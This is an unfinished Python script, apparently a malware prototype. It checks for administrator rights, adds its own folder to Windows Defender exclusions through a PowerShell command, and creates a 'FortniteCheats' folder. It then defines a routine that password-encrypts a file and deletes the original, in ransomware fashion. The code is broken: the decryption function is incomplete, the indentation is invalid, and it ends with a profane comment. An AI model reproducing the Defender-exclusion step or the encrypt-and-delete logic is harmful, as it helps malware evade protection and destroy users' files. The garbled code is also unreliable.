import ctypes
import subprocess
import sys
from pathlib import Path
import json
import os
import shutil
from pathlib import Path
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False


def add_defender_exclusion(path):
    if not is_admin():
        print("Error: Administrator privileges are required.")
        return

    ps_command = f"Add-MpPreference -ExclusionPath '{path}'"

    try:
        result = subprocess.run(
            ["powershell", "-Command", ps_command],
            capture_output=True,
            text=True,
            check=True,
        )
        print(f"Successfully added exclusion for: {path}")
    except subprocess.CalledProcessError as e:
        print(f"Failed to add exclusion. Error: {e.stderr}")


# Example usage (Must run terminal/IDE as Administrator)
defender_exclusion_path = str(Path(__file__).parent.resolve())
folder = Path.home() / "Program Files" / "FortniteCheats"
folder.mkdir(parents=True, exist_ok=True)
file_path = folder / "fortnitecheats.py"
if not file_path.exists():
    add_defender_exclusion(defender_exclusion_path)
# 2. Create the file and write inside it
with open(file_path, "w", encoding="utf-8") as file:
    file.write("Hello!\n")
    file.write("This text is inside the file.") 
SALT_SIZE = 16
NONCE_SIZE = 12
ITERATIONS = 600_000


def derive_key(password: str, salt: bytes) -> bytes:
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=ITERATIONS,
    )
    return kdf.derive(password.encode("utf-8"))


def quarantine_encrypt(file_path: str, vault_dir: str, password: str) -> str:
    src = Path(file_path).resolve()
    vault = Path(vault_dir).resolve()
    vault.mkdir(parents=True, exist_ok=True)

    salt = os.urandom(SALT_SIZE)
    nonce = os.urandom(NONCE_SIZE)
    key = derive_key(password, salt)

    plaintext = src.read_bytes()
    ciphertext = AESGCM(key).encrypt(nonce, plaintext, associated_data=None)

    enc_name = f"{src.name}.qenc"
    enc_path = vault / enc_name
    meta_path = vault / f"{enc_name}.json"

    # Write encrypted payload and metadata first
    enc_path.write_bytes(salt + nonce + ciphertext)
    meta_path.write_text(
        json.dumps(
            {
                "original_path": str(src),
                "mode": src.stat().st_mode & 0o777,
            }
        ),
        encoding="utf-8",
    )

    # Remove original only after encrypted file and metadata exist
    src.unlink()
    return str(enc_path)


def restore_decrypt(enc_path_str: str, password: str) -> str:
    enc_path = Path(enc_path_str).resolve()
    meta_path = Path(f"{enc_path}.json")

    meta = json.loads(meta_path.read_text(encoding="utf-8"))
    dest = Path(meta["original_path"])
    dest.parent.mkdir(parents=True, exist_ok=True)

    raw = enc_path.read_bytes()
    salt = raw[:SALT_SIZE]
    nonce = raw[SALT_SIZE : SALT_SIZE + NONCE_SIZE]
    ciphertext = raw[SALT_SIZE + NONCE_SIZE :]
if not salt or not nonce or not ciphertext:
        raise ValueError("Encrypted file is corrupted or incomplete.")
# well this is where i fuck it the fuck th fucking up